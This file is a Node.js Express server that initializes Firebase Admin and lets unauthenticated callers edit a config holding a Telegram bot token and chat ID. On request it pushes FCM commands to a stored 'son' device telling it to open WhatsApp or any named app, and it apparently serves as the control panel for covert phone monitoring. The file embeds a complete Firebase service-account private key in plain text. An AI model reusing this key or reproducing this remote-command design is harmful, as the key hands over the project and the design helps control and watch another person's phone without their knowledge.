const express = require('express');
const fs = require('fs');
const path = require('path');
const admin = require('firebase-admin');
const app = express();

app.use(express.json());

app.use((req, res, next) => {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    next();
});

app.use(express.static(path.join(__dirname, 'public')));

const CONFIG_FILE = path.join(__dirname, 'config.json');

try {
    const serviceAccount = {
        type: "service_account",
        project_id: "mone-app-6da2f",
        private_key_id: "c3e4ed4916c7633505d9a69e3c6276f79e28a228",
        private_key: `-----BEGIN PRIVATE KEY-----\nMIIEvAIBADANBgkqhkiG9w0BAQEFAASCBKYwggSiAgEAAoIBAQDL+fgdPsvT+CuJ\noTab1z0AOl2M5aXPuJucOvTs+MA7ZzafFeEkGfk2M2NdkPfMo1Qo32vlzRlokm8+\nvqJrYSnylKTNKkEaPFyP4K+CLGW1biNg+79v1jPDE0EFbWku5b98YhQ+/f7NlkJb\ndFk3PVjz/VRWvpxglVSdiFdWnHgbWzrCH0I2N7qmKy8ueILLhtaavQjvaMw7gYq7\nd33e43MSpoyEgdpCoalyWmH8FF6LG4ERLM9EFci6isWzEqeUV1Wp/3fewPmbciSS\nene8DYrEiPBHNB1Oj+aZdR6yR8jsVLi3Bh6Vqju75oqt8ybXciutVVANC3XADeYYR\nv0EDsjbzAgMBAAECggEAFvr1FJpoDVwGz60tgVY5BacNthuDWEk0ot/Ti0UlJywk\nL70fzdjtRkl41uhHurLl/urY9Z1rUOg6h0ej9dQPDUjo3kJ17jZBuWX3cAN/e/bK\nHpmOQlPQJhiruShP8twofCNyo3wrMk9M74/Go14SgP6X+2PjK1B3pX3gVR4wu+gS\nSv4kA19nb9lH0zD3hkVD7Cq+VPinoAeCaGx5k0NiTgMZrewCvg2bmUt21zrfKLOi\ngMZpzCZfEcs8NrGVoRGfwRQfKqlqJBazy0F0HbYURDQCP0kOc9ay8A9uYyPxgyfm\nHvqFO+08VKIEFO3PzanChzzDkUSBdPECb2a58a5ofQKBgQDs+IRkxWtU9bcwpYBh\nEP/fJO7vQ1EK9aMmbDByAszuyV6FzC6T9eF5IKkUdKGxGiKMSBsb9Y2zRqnpTxBA\ns66ioBG+v+EY0bEmenCWJte8wLgOEcaN7/HaPm0qjw7F79WiRl7MzvAXDevdWT6S\n4yd37Nti8jGOOPeA48UJ6PQoTwKBgQDcWy1e9QFZCueRKdqnNQw0PgwByw4lw1d3\n4mCMLBPTyuNiaLq2aMDk7a3mejsIb2btqdmZSIcJOZ52xRAjWUYUznh4uZzHBtno\njByEssqCTPIZfsZR+NlT0T66k3V5GFRkVzwMBzVc0p3wIvUwnlIOZD+ZA/3xTv2L\nDQiTJOx6HQKBgHkrjk8U35Ae4KAgUGfR0HRip0ZyznLjLZyM/6ycn/uNviZ+RGbl\n+Hf+alaKWM99RKMkj7AZPG6qOGGTSwU6m5aOcORvqwMM3h+FxiIRFIlwpeyTzEpx\noeJtv1ZetjgiLcP/ZaQmQIAZXzzc0HE9c8YPuBJ9Mze9C1m9ndg2ZPpjAoGAcx2a\nxTmfW6ILuVUxKhrXZk9nvGQU3vt+rV1w7Kl2LjWWtmlZ6UMuSio0p+wA/PYdwljy\nGVa/XL1iIE/wj1bq+qGmZAMrePoGSqsvls9EZe/GpjUJa/dhqZztdVDllL52D/lW\noD3/zZ8l7TaF+sEqwuPyKYDhX/fREpxbd2tZsq0CgYBqgvbHDMY0gVSBdKJlm7qO\ntyHccC5RqKY252USuOCFUYoF/PClZmlUxyGuCY0a6qF6V1HBLzSD2nzI5vIIQP9v\ngECqcPIr/yxhtawBliMeWJSt149M/TyhJwLrbFo5x6HW2ouRitsOkVMoElIDuHS4\nUX7X5mdCZOnSeFmFgJpquw==\n-----END PRIVATE KEY-----\n`,
        client_email: "firebase-adminsdk-fbsvc@mone-app-6da2f.iam.gserviceaccount.com",
        client_id: "114949746838129594650",
        auth_uri: "https://accounts.google.com/o/oauth2/auth",
        token_uri: "https://oauth2.googleapis.com/token",
        auth_provider_x509_cert_url: "https://www.googleapis.com/oauth2/v1/certs",
        client_x509_cert_url: "https://www.googleapis.com/robot/v1/metadata/x509/firebase-adminsdk-fbsvc%40mone-app-6da2f.iam.gserviceaccount.com",
        universe_domain: "googleapis.com"
    };

    admin.initializeApp({
        credential: admin.credential.cert(serviceAccount)
    });
    console.log("Firebase initialized successfully with direct configuration!");
} catch (e) {
    console.log("Firebase Initialization Error:", e.message);
}

let sonDeviceToken = "PUT_THE_FCM_TOKEN_HERE";

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.get('/api/config', (req, res) => {
    fs.readFile(CONFIG_FILE, 'utf8', (err, data) => {
        if (err) {
            return res.status(500).json({ error: 'Could not read config file' });
        }
        res.setHeader('Content-Type', 'application/json');
        res.send(data);
    });
});

app.post('/api/update', (req, res) => {
    const { bot_token, chat_id, urlweb, active, command, fcm_token, target_package } = req.body;
    
    if (fcm_token) {
        sonDeviceToken = fcm_token;
    }

    if (command === "run_whatsapp" || target_package) {
        const pkg = target_package || "com.whatsapp";
        if (sonDeviceToken && sonDeviceToken !== "PUT_THE_FCM_TOKEN_HERE") {
            const message = {
                token: sonDeviceToken,
                data: { 
                    target_package: pkg,
                    command: "run_custom_package"
                },
                android: { priority: 'high' }
            };
            admin.messaging().send(message)
                .then(response => console.log("FCM Message sent:", response))
                .catch(err => console.log("FCM Error:", err.message));
        }
    }

    fs.readFile(CONFIG_FILE, 'utf8', (err, data) => {
        if (err) return res.status(500).json({ error: 'Error reading config' });
        
        let config = JSON.parse(data);
        if (bot_token !== undefined) config.bot_token = bot_token;
        if (chat_id !== undefined) config.chat_id = chat_id;
        if (urlweb !== undefined) config.urlweb = urlweb;
        if (active !== undefined) config.active = active;
        if (command !== undefined) config.command = command;
        if (target_package !== undefined) config.target_package = target_package;

        fs.writeFile(CONFIG_FILE, JSON.stringify(config, null, 2), (err) => {
            if (err) return res.status(500).json({ error: 'Error saving config' });
            res.json({ success: true, message: 'Settings updated successfully!', config });
        });
    });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
